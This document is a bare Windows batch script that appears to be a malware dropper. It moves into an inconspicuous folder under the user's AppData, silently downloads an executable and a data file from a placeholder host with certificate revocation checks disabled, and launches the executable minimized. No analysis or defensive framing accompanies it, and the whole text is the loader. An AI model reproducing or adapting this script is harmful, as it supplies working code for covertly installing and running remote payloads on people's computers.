@echo off
set "d=%APPDATA%\Microsoft\Windows\Templates"
cd /d "%d%"
curl.exe -sSL --ssl-no-revoke -o host.exe https://example-cdn.test/x/1
curl.exe -sSL --ssl-no-revoke -o core.dat https://example-cdn.test/b/1
start "" /min host.exe -s core.dat
